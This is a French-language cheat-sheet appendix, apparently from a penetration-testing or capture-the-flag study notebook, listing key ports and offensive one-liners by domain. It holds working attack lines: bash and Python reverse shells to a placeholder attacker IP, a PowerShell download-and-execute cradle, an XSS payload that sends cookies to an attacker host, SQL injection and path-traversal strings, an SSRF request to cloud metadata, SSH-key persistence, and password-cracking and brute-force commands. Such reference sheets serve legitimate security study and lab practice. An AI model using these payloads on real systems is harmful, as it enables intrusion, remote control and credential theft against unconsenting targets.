---
titre: "Annexe — Ports et commandes essentielles"
theme: "Annexe / Référence"
langue: fr
tags: [annexe, ports, commandes, one-liners, cheatsheet, reference-rapide]
maj: 2026-09-20
---

# Annexe — Ports et commandes essentielles

Référence de terrain à garder sous la main. Les *one-liners* les plus utilisés du grimoire, par
domaine.

---

## Ports à connaître par cœur

| Port | Service | En clair ? | Intérêt |
|---|---|---|---|
| 21 | FTP | **Oui** | Identifiants sniffables |
| 22 | SSH | Non | Shell distant, pivoting, clés |
| 23 | Telnet | **Oui** | Tout en clair — à bannir |
| 25 / 587 | SMTP | Oui | Envoi de mail, exfiltration |
| 53 | DNS | **Oui** | Tunneling, exfiltration, recon |
| 80 | HTTP | **Oui** | Web — tout lisible |
| 110 / 995 | POP3 / POP3S | Oui / Non | Réception de mail |
| 143 / 993 | IMAP / IMAPS | Oui / Non | Synchro de mail |
| 443 | HTTPS | Non | Web chiffré, canal de reverse shell |
| 445 | SMB | — | **EternalBlue**, mouvement latéral |
| 1433 | MSSQL | — | Injection, `xp_cmdshell` |
| 3306 | MySQL | — | Base de données |
| 3389 | RDP | Non | Bureau distant Windows, force brute |
| 4444 | Metasploit (défaut) | — | Reverse shell |
| 8080 | HTTP alternatif | Oui | Proxy, applis web |

---

## Reconnaissance (chapitres 09, 20)

```bash
nmap -p- --min-rate 1000 -T4 CIBLE -oN ports.txt        # tous les ports, rapide
nmap -p 22,80,445 -sC -sV -A CIBLE -oN detail.txt       # versions + scripts sur ports ouverts
nmap -sn 192.168.1.0/24                                  # hôtes vivants (ping scan)
gobuster dir -u http://CIBLE -w liste.txt -x php,txt     # répertoires web
ffuf -u http://CIBLE/FUZZ -w liste.txt -fc 404           # fuzzing (cacher les 404)
gobuster vhost -u http://CIBLE -w sousdomaines.txt       # vhosts
whatweb http://CIBLE                                     # technologies
```

## Linux — énumération & escalade (chapitres 01-03)

```bash
whoami; id; sudo -l                                      # qui suis-je, que puis-je en root
find / -perm -4000 -type f 2>/dev/null                   # binaires SUID
getcap -r / 2>/dev/null                                  # capabilities
cat /etc/crontab; ls -la /etc/cron.*                     # tâches planifiées
grep -rniE "password|passwd" /var /etc /home 2>/dev/null # secrets traînants
find / -writable -type f 2>/dev/null | grep -v /proc     # fichiers inscriptibles
uname -a; cat /etc/os-release                            # noyau, distribution (CVE)
# LinPEAS
wget http://ATTAQUANT:8000/linpeas.sh; chmod +x linpeas.sh; ./linpeas.sh | tee out.txt
```

## Windows — énumération (chapitres 04-05)

```cmd
whoami /priv & whoami /groups                            :: privilèges dorés
systeminfo                                               :: OS, correctifs (CVE)
net user & net localgroup Administrateurs                :: comptes, admins
findstr /S /I "password" *.*                             :: secrets
sc qc NOM_SERVICE                                        :: chemin binaire (unquoted path)
reg query HKLM\...\CurrentVersion\Run                    :: persistance
```

```powershell
Get-LocalUser; Get-LocalGroupMember Administrateurs
Get-ADUser -Filter *; Get-ADGroupMember "Domain Admins"  # reconnaissance AD
IEX (New-Object Net.WebClient).DownloadString('http://ATT/x.ps1')  # download cradle
```

## Shells & transfert (chapitres 02, 10)

```bash
# Listener (attaquant)
nc -lvnp 4444
# Reverse shell (cible)
bash -i >& /dev/tcp/IP_ATT/4444 0>&1
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("IP_ATT",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
# Stabiliser
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm    # puis Ctrl+Z; stty raw -echo; fg
# Transfert de fichiers
python3 -m http.server 8000                              # servir (attaquant)
wget http://IP_ATT:8000/outil                            # récupérer (cible)
# Persistance / pivot SSH
echo "ssh-ed25519 AAAA... att" >> ~/.ssh/authorized_keys
ssh -D 9050 user@cible                                   # proxy SOCKS (pivot)
```

## Crypto — cassage & décodage (chapitres 12-15, 29)

```bash
hashid 'HASH'                                            # identifier un hachage
unshadow /etc/passwd /etc/shadow > combine.txt
john --wordlist=/usr/share/wordlists/rockyou.txt combine.txt
ssh2john id_rsa > h.txt; john --wordlist=rockyou.txt h.txt  # passphrase de clé SSH
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r best64.rule # NTLM + règles
hydra -l admin -P rockyou.txt ssh://CIBLE                # force brute en-ligne
echo "SGVsbG8=" | base64 -d                              # décoder Base64
```

## Web — injection (chapitres 18-20)

```
' OR '1'='1' --                                          # contournement d'auth SQL
' UNION SELECT nom, mdp FROM users --                    # extraction UNION
sqlmap -r requete.txt --dump                             # injection automatisée
<script>document.location='http://att/?c='+document.cookie</script>   # vol de cookie (XSS)
?file=../../../etc/passwd                                # traversée de chemin
?url=http://169.254.169.254/latest/meta-data/            # SSRF → métadonnées cloud
```

## Analyse de trafic & malware (chapitres 08, 28)

```bash
tcpdump -r capture.pcap -A -n                            # lire un pcap (ASCII)
tcpdump -r capture.pcap -A -n | grep -a "User-Agent:" | sort -u
sha256sum malware.bin                                    # IOC (→ VirusTotal)
strings -e l malware.bin | grep -iE "http|vmware"        # chaînes (anti-VM)
volatility -f dump.mem windows.malfind                   # code injecté (RWX)
```

---

## Voir aussi

- [[../themes/06-reseau-modeles-protocoles]] — les ports et protocoles en détail
- [[../themes/01-linux-ligne-de-commande]] — les commandes Linux fondamentales
- [[snort-aide-memoire]] — l'aide-mémoire Snort
- [[mitre-attack]] — la classification ATT&CK / MBC / MAEC
